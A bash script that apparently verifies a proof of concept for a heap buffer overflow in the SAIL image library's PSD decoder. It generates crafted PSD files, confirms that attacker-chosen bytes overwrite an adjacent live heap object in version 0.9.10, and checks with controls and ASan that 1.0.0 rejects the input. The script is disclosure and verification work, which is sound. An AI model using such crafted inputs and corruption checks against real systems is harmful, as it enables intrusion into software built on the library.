#!/usr/bin/env bash
# sailpsd2shell scaled experiment: real glibc, public SAIL API, live adjacent
# heap object. Author observation only; independent witness replay is owed.
set -u
cd "$(dirname "$0")"
ROOT="$PWD"
mkdir -p evidence

pass=0; fail=0
ok()  { echo "PASS $1"; pass=$((pass+1)); }
bad() { echo "FAIL $1"; fail=$((fail+1)); }
need() { grep -Fq -- "$2" "$1" 2>/dev/null; }

echo "== pins =="
for pair in \
 "make-poc-scale.py 0a78623d3386963ebd0bba4b21eb81e8abaaa3ed4c54e3f0dcb44cac711c8332" \
 "consumer-scale.c 8451733df5fbc00a84379ac3b80e8c08ff7b6d54583960981ec6f3e4ce5ef6e7"; do
    set -- $pair
    got=$(sha256sum "$1" | cut -d' ' -f1)
    [ "$got" = "$2" ] && ok "pin $1" || bad "pin $1 ($got != $2)"
done

bash run-all.sh > evidence/scale-run-all.log 2>&1 \
    && ok "base 42/0 matrix" || bad "base 42/0 matrix"
need evidence/scale-run-all.log 'TOTAL: 42 PASS / 0 FAIL' \
    && ok "base matrix 42 PASS / 0 FAIL" || bad "base matrix total"

echo "== generate and pin scaled inputs =="
python3 make-poc-scale.py evidence > evidence/scale-generate.log 2>&1 \
    && ok "generate scaled PSDs" || bad "generate scaled PSDs"
for pair in \
 "attack-64x8.psd e826990b33d4c3f0900dadaa5710b38574b119c869f66058adfb929438cbc2f8" \
 "attack-64x128.psd 93f7987229f7fb5f7f707ec439abcf40d823696e538df27fa89f8f335f7a5697" \
 "safe-64x8-depth1.psd c7672f94256c964cd5869a8a545f2adec3eacc15553a7c02c266a7950943fe68" \
 "safe-64x128-depth1.psd 6459c74bf2669f9f7b03b8ecef9fb027a5e1bff5f0596640f67799883e3f18a3"; do
    set -- $pair
    got=$(sha256sum "evidence/$1" | cut -d' ' -f1)
    [ "$got" = "$2" ] && ok "pin $1" || bad "pin $1 ($got != $2)"
done

compile_consumer() {
    tag=$1; src=$2; extra=$3
    gcc -g -O0 -I "$src/src" $extra -I "build-$tag/include" consumer-scale.c \
        -Wl,--start-group build-$tag/src/sail/libsail.a \
        build-$tag/src/sail-codecs-archive/libsail-codecs.a \
        build-$tag/src/sail-common/libsail-common.a \
        build-$tag/src/sail-manip/libsail-manip.a -Wl,--end-group \
        -lm -o "evidence/consumer-$tag-bin" 2> "evidence/compile-consumer-$tag.log"
}
compile_consumer vuln-plain sail-0.9.10 "" \
    && ok "compile vulnerable consumer" || bad "compile vulnerable consumer"
compile_consumer fixed-plain sail-1.0.0 "-I$ROOT/stubs" \
    && ok "compile fixed consumer" || bad "compile fixed consumer"

echo "== real allocator, live adjacent object =="
MALLOC_CHECK_=3 timeout 20 ./evidence/consumer-vuln-plain-bin evidence/attack-64x128.psd \
    > evidence/scale-consumer-vuln-attack-64x128.out 2>&1
rc=$?
[ "$rc" -eq 0 ] && ok "vulnerable consumer attack rc=0 under MALLOC_CHECK_=3" || bad "vulnerable consumer rc=$rc"
out=evidence/scale-consumer-vuln-attack-64x128.out
need "$out" 'delta=-1040' && ok "pixel chunk immediately precedes live victim" || bad "no adjacency"
need "$out" 'victim_head=38393a3b3c3d3e3f404142434445464748494a4b4c4d4e4f505152535455565758595a5b5c5d5e5f' \
    && ok "chosen 38..5f overwrite live victim bytes" || bad "chosen bytes absent"
need "$out" 'victim_clean=0' && ok "vulnerable victim corrupted" || bad "vulnerable victim clean"

echo "== controls =="
for spec in 'vuln-plain evidence/attack-64x8.psd' \
            'vuln-plain evidence/safe-64x128-depth1.psd' \
            'fixed-plain evidence/attack-64x128.psd' \
            'fixed-plain evidence/safe-64x128-depth1.psd'; do
    set -- $spec
    name="$1-$(basename "$2" .psd)"
    MALLOC_CHECK_=3 timeout 20 "./evidence/consumer-$1-bin" "$2" > "evidence/scale-consumer-$name.out" 2>&1
    rc=$?
    out="evidence/scale-consumer-$name.out"
    if [ "$1" = fixed-plain ] && [ "$2" = evidence/attack-64x128.psd ]; then
        need "$out" 'rc=201' && ok "fixed consumer rejects attack rc=201" || bad "fixed consumer rc=$rc"
    else
        [ "$rc" -eq 0 ] && ok "$name rc=0" || bad "$name rc=$rc"
    fi
    need "$out" 'victim_clean=1' && ok "$name victim clean" || bad "$name victim corrupted"
done

echo "== ASan scaled geometry =="
for spec in 'attack-64x8.psd 64-byte' 'attack-64x128.psd 1024-byte'; do
    set -- $spec
    out="evidence/scale-asan-$1.out"
    ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 timeout 20 \
        ./evidence/vuln-gcc-asan-bin "evidence/$1" > "$out" 2>&1
    rc=$?
    [ "$rc" -ne 0 ] && ok "$1 ASan rc=$rc" || bad "$1 ASan rc=0"
    need "$out" 'heap-buffer-overflow' && need "$out" 'WRITE of size 1' \
        && need "$out" 'psd.c:354' && need "$out" "$2 region" \
        && ok "$1 ASan WRITE-1 at psd.c:354 in $2 region" || bad "$1 ASan oracle"
done

echo "TOTAL: $pass PASS / $fail FAIL"
[ "$fail" -eq 0 ]
